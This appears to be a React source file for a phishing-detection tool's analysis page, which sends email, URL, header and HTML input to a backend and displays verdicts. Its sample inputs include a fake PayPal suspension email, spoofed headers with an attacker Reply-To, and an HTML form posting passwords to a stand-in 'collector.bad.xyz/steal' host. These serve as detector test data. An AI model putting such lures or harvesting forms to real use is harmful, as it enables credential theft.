import { useState } from 'react'
import { useSearchParams } from 'react-router-dom'
import {
  AlertCircle,
  CheckCircle2,
  Code2,
  FileUp,
  Globe,
  ImagePlus,
  Layers,
  Link2,
  Loader2,
  Mail,
  RotateCcw,
  Shield,
  ShieldAlert,
  ShieldCheck,
} from 'lucide-react'
import { analyzeEmail, analyzeEml, analyzeMultimodal, analyzeScreenshot } from '../api/client.js'
import AppSidebar from '../components/AppSidebar.jsx'
import RiskGauge from '../components/RiskGauge.jsx'
import ShapChart from '../components/ShapChart.jsx'
import VerdictBadge from '../components/VerdictBadge.jsx'

const NEU_CARD =
  'rounded-2xl bg-[#EFEEE9] shadow-[8px_8px_18px_#d8d6ce,-8px_-8px_18px_#ffffff]'
const NEU_INSET =
  'rounded-xl bg-[#EFEEE9] shadow-[inset_3px_3px_7px_#d8d6ce,inset_-3px_-3px_7px_#ffffff] focus:outline-none focus:ring-2 focus:ring-[#54745A]/30'
const NEU_PILL =
  'rounded-xl bg-[#EFEEE9] shadow-[inset_2px_2px_5px_#d8d6ce,inset_-2px_-2px_5px_#ffffff]'
const NEU_BTN =
  'rounded-xl bg-[#54745A] text-[#F6F5F0] shadow-[4px_4px_10px_#cfd0c9,-4px_-4px_10px_#ffffff] transition-all hover:bg-[#46614B] active:shadow-[inset_2px_2px_6px_#324735] disabled:opacity-60'
const NEU_BTN_GHOST =
  'rounded-xl bg-[#EFEEE9] text-[#434D44] shadow-[4px_4px_10px_#d8d6ce,-4px_-4px_10px_#ffffff] transition-all hover:text-[#202820] active:shadow-[inset_2px_2px_5px_#d8d6ce,inset_-2px_-2px_5px_#ffffff]'

const META = {
  email: { title: 'Email Content', subtitle: 'Paste an email or attach an .eml file for hybrid ML + SHAP analysis.', icon: Mail },
  url: { title: 'URL Intelligence', subtitle: 'Inspect registrable domain, IP hosts, punycode, and lexical risk signals offline.', icon: Globe },
  headers: { title: 'Email Headers', subtitle: 'Inspect From, Reply-To, Return-Path, and SPF/DKIM/DMARC authentication.', icon: Shield },
  html: { title: 'HTML Status', subtitle: 'Statically inspect forms, password fields, external actions, and inline scripts.', icon: Code2 },
}

function parseHeadersText(raw) {
  const headers = {}
  raw
    .split(/\r?\n/)
    .map((l) => l.trim())
    .filter(Boolean)
    .forEach((line) => {
      const idx = line.indexOf(':')
      if (idx === -1) return
      const key = line.slice(0, idx).trim()
      const val = line.slice(idx + 1).trim()
      if (!key || !val) return
      if (!headers[key]) headers[key] = []
      headers[key].push(val)
    })
  return Object.keys(headers).length ? headers : null
}

function StatTile({ label, value }) {
  return (
    <div className={`${NEU_PILL} px-4 py-3`}>
      <p className="text-[11px] font-medium uppercase tracking-wider text-[#6B746C]">{label}</p>
      <p className="mt-1 truncate text-sm font-semibold text-[#202820]">{String(value)}</p>
    </div>
  )
}

export default function AnalysisPage() {
  const [searchParams, setSearchParams] = useSearchParams()
  const mode = searchParams.get('mode') || 'email'
  const info = META[mode] || META.email
  const HeaderIcon = info.icon

  const [subject, setSubject] = useState('')
  const [sender, setSender] = useState('')
  const [content, setContent] = useState('')
  const [emlFile, setEmlFile] = useState(null)
  const [screenshotFile, setScreenshotFile] = useState(null)
  const [url, setUrl] = useState('')
  const [headersText, setHeadersText] = useState('')
  const [htmlContent, setHtmlContent] = useState('')

  const [loading, setLoading] = useState(false)
  const [error, setError] = useState('')
  const [result, setResult] = useState(null)

  const populated = {
    email: Boolean(content.trim() || emlFile || screenshotFile),
    url: Boolean(url.trim()),
    headers: Boolean(headersText.trim()),
    html: Boolean(htmlContent.trim()),
  }
  const populatedCount = Object.values(populated).filter(Boolean).length

  const handleLoadSample = () => {
    setError('')
    if (mode === 'email') {
      setSubject('Urgent Account Verification')
      setSender('security@paypal-alert.xyz')
      setContent(
        'Dear Customer,\n\nYour PayPal account will be suspended today. Verify your account immediately using the link below.\n\nhttp://fake-paypal.xyz/login\n\nRegards,\nSecurity Team'
      )
    } else if (mode === 'url') {
      setUrl('http://192.0.2.10/login?verify=paypal-account')
    } else if (mode === 'headers') {
      setHeadersText(
        'From: Security <security@paypal.com>\nReply-To: attacker@paypal-alert.xyz\nAuthentication-Results: mx.example.com; spf=fail; dkim=pass; dmarc=fail'
      )
    } else {
      setHtmlContent(
        '<form action="https://collector.bad.xyz/steal">\n  <input type="password" name="pw" />\n</form>\n<script>eval("x")</script>'
      )
    }
  }

  const handleClear = () => {
    setError('')
    setResult(null)
    if (mode === 'email') {
      setSubject('')
      setSender('')
      setContent('')
      setEmlFile(null)
      setScreenshotFile(null)
    } else if (mode === 'url') {
      setUrl('')
    } else if (mode === 'headers') {
      setHeadersText('')
    } else {
      setHtmlContent('')
    }
  }

  const runAnalysis = async (combined = false) => {
    setError('')
    setResult(null)
    setLoading(true)
    try {
      if (combined) {
        if (emlFile) {
          const data = await analyzeEml(emlFile, { url, htmlContent })
          setResult({ kind: 'multimodal', data })
        } else {
          const data = await analyzeMultimodal({
            subject,
            sender,
            content,
            url: url.trim() || null,
            headers: parseHeadersText(headersText),
            html_content: htmlContent.trim() || null,
          })
          setResult({ kind: 'multimodal', data })
        }
        return
      }

      if (mode === 'email') {
        if (emlFile) {
          const data = await analyzeEml(emlFile, { url, htmlContent })
          setResult({ kind: 'multimodal', data })
        } else if (screenshotFile) {
          const data = await analyzeScreenshot(screenshotFile, { subject, sender, url })
          setResult({ kind: 'multimodal', data })
        } else {
          if (content.trim().length < 5) {
            throw new Error('Paste email content, attach an .eml file, or attach a screenshot.')
          }
          const data = await analyzeEmail({ subject, sender, content })
          setResult({ kind: 'email', data })
        }
      } else if (mode === 'url') {
        if (!url.trim()) throw new Error('Enter a URL to inspect.')
        const data = await analyzeMultimodal({ url: url.trim() })
        setResult({ kind: 'multimodal', data })
      } else if (mode === 'headers') {
        const parsed = parseHeadersText(headersText)
        if (!parsed) throw new Error('Paste at least one Header: Value line.')
        const data = await analyzeMultimodal({ headers: parsed })
        setResult({ kind: 'multimodal', data })
      } else {
        if (!htmlContent.trim()) throw new Error('Paste HTML markup to inspect.')
        const data = await analyzeMultimodal({ html_content: htmlContent.trim(), url: url.trim() || null })
        setResult({ kind: 'multimodal', data })
      }
    } catch (err) {
      setError(err.message || 'Analysis failed. Verify the backend is running on port 8000.')
    } finally {
      setLoading(false)
    }
  }

  const mm = result?.kind === 'multimodal' ? result.data : null
  const urlFeats = mm?.modalities?.url?.available ? mm.modalities.url.features : null
  const headerFeats = mm?.modalities?.header?.available ? mm.modalities.header.features : null
  const htmlFeats = mm?.modalities?.html?.available ? mm.modalities.html.features : null

  return (
    <div className="flex min-h-screen flex-col overflow-x-clip bg-[#EFEEE9] md:flex-row">
      <AppSidebar />

      <main className="min-w-0 flex-1 px-5 py-8 sm:px-8 lg:px-14 lg:py-10">
        <div className="mx-auto max-w-4xl">
          {/* Header + compact modality session tracker */}
          <header className="mb-7 flex flex-col gap-4 sm:flex-row sm:items-end sm:justify-between">
            <div className="flex items-start gap-3.5">
              <div className={`${NEU_CARD} flex h-11 w-11 shrink-0 items-center justify-center rounded-xl text-[#54745A]`}>
                <HeaderIcon size={20} strokeWidth={1.8} />
              </div>
              <div>
                <h1 className="text-2xl font-semibold tracking-tight text-[#202820] sm:text-[28px]">
                  {info.title}
                </h1>
                <p className="mt-1 text-sm text-[#5E685F]">{info.subtitle}</p>
              </div>
            </div>

            <div className="flex flex-wrap gap-1.5">
              {Object.entries(populated).map(([key, ready]) => (
                <button
                  key={key}
                  type="button"
                  onClick={() => setSearchParams({ mode: key })}
                  className={`rounded-lg px-2.5 py-1 text-[11px] font-medium capitalize transition-all ${
                    mode === key
                      ? 'bg-[#54745A] text-[#F6F5F0] shadow-xs'
                      : ready
                        ? 'bg-[#EFEEE9] text-[#3B5540] shadow-[2px_2px_5px_#d8d6ce,-2px_-2px_5px_#ffffff]'
                        : 'bg-[#EFEEE9] text-[#8B938C] shadow-[inset_1px_1px_3px_#d8d6ce,inset_-1px_-1px_3px_#ffffff]'
                  }`}
                >
                  {ready ? '● ' : '○ '}
                  {key}
                </button>
              ))}
            </div>
          </header>

          {/* Input Card */}
          <form
            onSubmit={(e) => {
              e.preventDefault()
              runAnalysis(false)
            }}
            className={`${NEU_CARD} p-6 sm:p-8`}
          >
            {mode === 'email' && (
              <div className="space-y-4">
                <div className="grid gap-4 sm:grid-cols-2">
                  <input
                    type="text"
                    value={subject}
                    onChange={(e) => setSubject(e.target.value)}
                    placeholder="Subject (optional)"
                    className={`${NEU_INSET} w-full px-4 py-3 text-sm text-[#202820] placeholder-[#7B847C]`}
                  />
                  <input
                    type="text"
                    value={sender}
                    onChange={(e) => setSender(e.target.value)}
                    placeholder="Sender email (optional)"
                    className={`${NEU_INSET} w-full px-4 py-3 text-sm text-[#202820] placeholder-[#7B847C]`}
                  />
                </div>
                <textarea
                  rows={7}
                  value={content}
                  onChange={(e) => setContent(e.target.value)}
                  placeholder="Paste full email body..."
                  className={`${NEU_INSET} w-full resize-y px-4 py-3.5 text-sm leading-relaxed text-[#202820] placeholder-[#7B847C]`}
                />
                <div className="flex flex-wrap items-center justify-between gap-2">
                  <div className="flex flex-wrap items-center gap-4">
                    <label className="inline-flex cursor-pointer items-center gap-2 rounded-lg px-2 py-1 text-xs font-medium text-[#5E685F] hover:text-[#202820]">
                      <FileUp size={14} />
                      <span>{emlFile ? emlFile.name : 'Attach .eml file (optional)'}</span>
                      <input
                        type="file"
                        accept=".eml,message/rfc822"
                        className="hidden"
                        onChange={(e) => {
                          const f = e.target.files?.[0] || null
                          setEmlFile(f)
                          if (f) setScreenshotFile(null)
                        }}
                      />
                    </label>
                    <label className="inline-flex cursor-pointer items-center gap-2 rounded-lg px-2 py-1 text-xs font-medium text-[#5E685F] hover:text-[#202820]">
                      <ImagePlus size={14} />
                      <span>{screenshotFile ? screenshotFile.name : 'Attach screenshot (PNG/JPG)'}</span>
                      <input
                        type="file"
                        accept="image/png,image/jpeg,image/webp"
                        className="hidden"
                        onChange={(e) => {
                          const f = e.target.files?.[0] || null
                          setScreenshotFile(f)
                          if (f) setEmlFile(null)
                        }}
                      />
                    </label>
                  </div>
                  {(emlFile || screenshotFile) && (
                    <button
                      type="button"
                      onClick={() => {
                        setEmlFile(null)
                        setScreenshotFile(null)
                      }}
                      className="text-xs text-[#8F3C31] hover:underline"
                    >
                      Remove file
                    </button>
                  )}
                </div>
              </div>
            )}

            {mode === 'url' && (
              <input
                type="text"
                value={url}
                onChange={(e) => setUrl(e.target.value)}
                placeholder="https://example.com/login"
                className={`${NEU_INSET} w-full px-4 py-3.5 text-sm text-[#202820] placeholder-[#7B847C]`}
              />
            )}

            {mode === 'headers' && (
              <textarea
                rows={8}
                value={headersText}
                onChange={(e) => setHeadersText(e.target.value)}
                placeholder={'From: security@paypal.com\nReply-To: attacker@evil.xyz\nAuthentication-Results: mx; spf=fail; dkim=pass; dmarc=fail'}
                className={`${NEU_INSET} w-full resize-y px-4 py-3.5 font-mono text-xs leading-relaxed text-[#202820] placeholder-[#7B847C]`}
              />
            )}

            {mode === 'html' && (
              <div className="space-y-4">
                <input
                  type="text"
                  value={url}
                  onChange={(e) => setUrl(e.target.value)}
                  placeholder="Page URL (optional, used to detect external form destinations)"
                  className={`${NEU_INSET} w-full px-4 py-3 text-sm text-[#202820] placeholder-[#7B847C]`}
                />
                <textarea
                  rows={8}
                  value={htmlContent}
                  onChange={(e) => setHtmlContent(e.target.value)}
                  placeholder={'<form action="https://collector.bad.xyz/steal">\n  <input type="password" name="pw" />\n</form>'}
                  className={`${NEU_INSET} w-full resize-y px-4 py-3.5 font-mono text-xs leading-relaxed text-[#202820] placeholder-[#7B847C]`}
                />
              </div>
            )}

            {error && (
              <div className="mt-5 flex items-center gap-2 rounded-xl bg-[#B85D50]/10 px-4 py-3 text-xs text-[#8F3C31]">
                <AlertCircle size={15} className="shrink-0" />
                <span>{error}</span>
              </div>
            )}

            <div className="mt-6 flex flex-wrap items-center justify-between gap-3">
              <div className="flex flex-wrap items-center gap-3">
                <button
                  type="submit"
                  disabled={loading}
                  className={`${NEU_BTN} inline-flex items-center gap-2 px-5 py-2.5 text-sm font-medium`}
                >
                  {loading ? <Loader2 size={15} className="animate-spin" /> : <ShieldCheck size={15} />}
                  {loading ? 'Analysing' : `Analyse ${info.title.split(' ')[0]}`}
                </button>

                {populatedCount >= 2 && (
                  <button
                    type="button"
                    disabled={loading}
                    onClick={() => runAnalysis(true)}
                    className={`${NEU_BTN_GHOST} inline-flex items-center gap-2 px-4 py-2.5 text-sm font-medium`}
                  >
                    <Layers size={15} className="text-[#54745A]" />
                    Run Combined ({populatedCount})
                  </button>
                )}

                <button
                  type="button"
                  onClick={handleClear}
                  className={`${NEU_BTN_GHOST} inline-flex items-center gap-1.5 px-4 py-2.5 text-sm font-medium`}
                >
                  <RotateCcw size={14} />
                  Clear
                </button>
              </div>

              <button
                type="button"
                onClick={handleLoadSample}
                className="text-xs font-medium text-[#5E685F] underline-offset-4 hover:text-[#202820] hover:underline"
              >
                Load sample
              </button>
            </div>
          </form>

          {/* Rich Email ML + SHAP Result */}
          {result?.kind === 'email' && (
            <section className="mt-8 space-y-6">
              <div className={`${NEU_CARD} p-6 sm:p-8`}>
                <div className="flex flex-col justify-between gap-3 border-b border-[#DDDBD2] pb-5 sm:flex-row sm:items-start">
                  <div>
                    <VerdictBadge classification={result.data.classification} />
                    <h2 className="mt-2.5 text-2xl font-semibold text-[#202820]">{result.data.label}</h2>
                    <p className="mt-1 text-xs text-[#5E685F]">
                      Record #{result.data.id} &middot; {result.data.model_backend}
                    </p>
                  </div>
                  {result.data.detected_signals?.length > 0 && (
                    <div className="flex max-w-sm flex-wrap gap-1.5 sm:justify-end">
                      {result.data.detected_signals.slice(0, 4).map((sig, i) => (
                        <span key={i} className={`${NEU_PILL} px-2.5 py-1 text-[11px] font-medium text-[#434D44]`}>
                          {sig}
                        </span>
                      ))}
                    </div>
                  )}
                </div>
                <div className="mt-6">
                  <RiskGauge
                    riskScore={result.data.risk_score}
                    modelProbability={result.data.model_probability}
                    classification={result.data.classification}
                  />
                </div>
              </div>

              <div className={`${NEU_CARD} p-6 sm:p-8`}>
                <h3 className="text-base font-semibold text-[#202820]">SHAP Feature Attribution</h3>
                <p className="mt-1 text-xs text-[#5E685F]">Exact local contributions computed with TreeSHAP.</p>
                <div className="mt-5">
                  <ShapChart contributions={result.data.shap_contributions} />
                </div>
              </div>

              <div className="grid gap-6 md:grid-cols-2">
                <div className={`${NEU_CARD} p-6`}>
                  <h3 className="text-sm font-semibold text-[#202820]">Explanation</h3>
                  <p className="mt-2.5 text-sm leading-relaxed text-[#434D44]">{result.data.explanation}</p>
                  {result.data.extracted_urls?.length > 0 && (
                    <div className="mt-4 space-y-2 border-t border-[#DDDBD2] pt-4">
                      {result.data.extracted_urls.map((u, i) => (
                        <div key={i} className={`${NEU_PILL} px-3 py-2 text-xs`}>
                          <div className="flex items-center gap-1.5 break-all font-medium text-[#202820]">
                            <Link2 size={12} className="shrink-0 text-[#5E685F]" />
                            {u.url}
                          </div>
                        </div>
                      ))}
                    </div>
                  )}
                </div>
                <div className={`${NEU_CARD} p-6`}>
                  <h3 className="text-sm font-semibold text-[#202820]">Recommended Actions</h3>
                  <ul className="mt-2.5 space-y-2">
                    {result.data.recommendations?.map((rec, i) => (
                      <li key={i} className="flex items-start gap-2 text-sm text-[#434D44]">
                        <CheckCircle2 size={15} className="mt-0.5 shrink-0 text-[#54745A]" />
                        <span>{rec}</span>
                      </li>
                    ))}
                  </ul>
                </div>
              </div>
            </section>
          )}

          {/* Rich Multimodal / URL / Header / HTML Result */}
          {mm && (
            <section className="mt-8 space-y-6">
              <div className={`${NEU_CARD} p-6 sm:p-8`}>
                <div className="flex flex-wrap items-baseline justify-between gap-4 border-b border-[#DDDBD2] pb-4">
                  <div>
                    <p className="text-xs uppercase tracking-wider text-[#5E685F]">
                      Verdict &middot; Uncertainty: {mm.uncertainty_state}
                    </p>
                    <h2 className="mt-1 text-2xl font-semibold uppercase text-[#202820]">{mm.verdict}</h2>
                  </div>
                  {mm.probability_phishing !== null && mm.probability_phishing !== undefined && (
                    <div className="text-right">
                      <p className="text-xs text-[#5E685F]">Model Probability</p>
                      <p className="text-2xl font-semibold text-[#202820]">
                        {(mm.probability_phishing * 100).toFixed(1)}%
                      </p>
                    </div>
                  )}
                </div>
                <p className="mt-4 text-sm text-[#434D44]">{mm.explanation}</p>

                {urlFeats && (
                  <div className="mt-5 grid grid-cols-2 gap-3 sm:grid-cols-4">
                    <StatTile label="Domain" value={urlFeats.registrable_domain || '—'} />
                    <StatTile label="Subdomains" value={urlFeats.subdomain_count} />
                    <StatTile label="IP Host" value={urlFeats.is_ip_host ? 'Yes' : 'No'} />
                    <StatTile label="Punycode" value={urlFeats.has_punycode ? 'Yes' : 'No'} />
                  </div>
                )}

                {headerFeats && (
                  <div className="mt-5 grid grid-cols-2 gap-3 sm:grid-cols-4">
                    <StatTile label="SPF" value={headerFeats.spf_status} />
                    <StatTile label="DKIM" value={headerFeats.dkim_status} />
                    <StatTile label="DMARC" value={headerFeats.dmarc_status} />
                    <StatTile label="Reply-To Mismatch" value={headerFeats.reply_to_mismatch ? 'Yes' : 'No'} />
                  </div>
                )}

                {htmlFeats && (
                  <div className="mt-5 grid grid-cols-2 gap-3 sm:grid-cols-4">
                    <StatTile label="Forms" value={htmlFeats.form_count} />
                    <StatTile label="Password Inputs" value={htmlFeats.password_input_count} />
                    <StatTile label="External Actions" value={htmlFeats.external_form_actions?.length || 0} />
                    <StatTile label="Suspicious JS" value={htmlFeats.suspicious_js_count} />
                  </div>
                )}
              </div>

              {mm.consistency_checks?.length > 0 && (
                <div className={`${NEU_CARD} p-6`}>
                  <h3 className="text-sm font-semibold text-[#202820]">Cross-Modal Consistency</h3>
                  <div className="mt-3 space-y-2.5">
                    {mm.consistency_checks.map((chk) => (
                      <div key={chk.check_name} className={`${NEU_PILL} flex items-start gap-2.5 px-4 py-3 text-xs`}>
                        {chk.status === 'inconsistent' ? (
                          <ShieldAlert size={14} className="mt-0.5 shrink-0 text-[#B85D50]" />
                        ) : (
                          <CheckCircle2 size={14} className="mt-0.5 shrink-0 text-[#54745A]" />
                        )}
                        <div>
                          <p className="font-semibold text-[#202820]">
                            {chk.check_name} <span className="font-normal uppercase text-[#5E685F]">({chk.status})</span>
                          </p>
                          <p className="mt-0.5 text-[#434D44]">{chk.description}</p>
                        </div>
                      </div>
                    ))}
                  </div>
                </div>
              )}

              {mm.evidence?.length > 0 && (
                <div className={`${NEU_CARD} p-6`}>
                  <h3 className="text-sm font-semibold text-[#202820]">Extracted Evidence</h3>
                  <div className="mt-3 grid gap-2.5 sm:grid-cols-2">
                    {mm.evidence.map((ev, i) => (
                      <div key={i} className={`${NEU_PILL} flex items-start gap-2.5 px-4 py-3 text-xs`}>
                        {ev.direction === 'phishing' || ev.direction === 'inconsistent' ? (
                          <ShieldAlert size={14} className="mt-0.5 shrink-0 text-[#B85D50]" />
                        ) : (
                          <CheckCircle2 size={14} className="mt-0.5 shrink-0 text-[#54745A]" />
                        )}
                        <div>
                          <p className="font-semibold text-[#202820]">
                            {ev.feature} <span className="font-normal uppercase text-[#5E685F]">({ev.modality})</span>
                          </p>
                          <p className="mt-0.5 text-[#434D44]">{ev.description}</p>
                        </div>
                      </div>
                    ))}
                  </div>
                </div>
              )}
            </section>
          )}
        </div>
      </main>
    </div>
  )
}
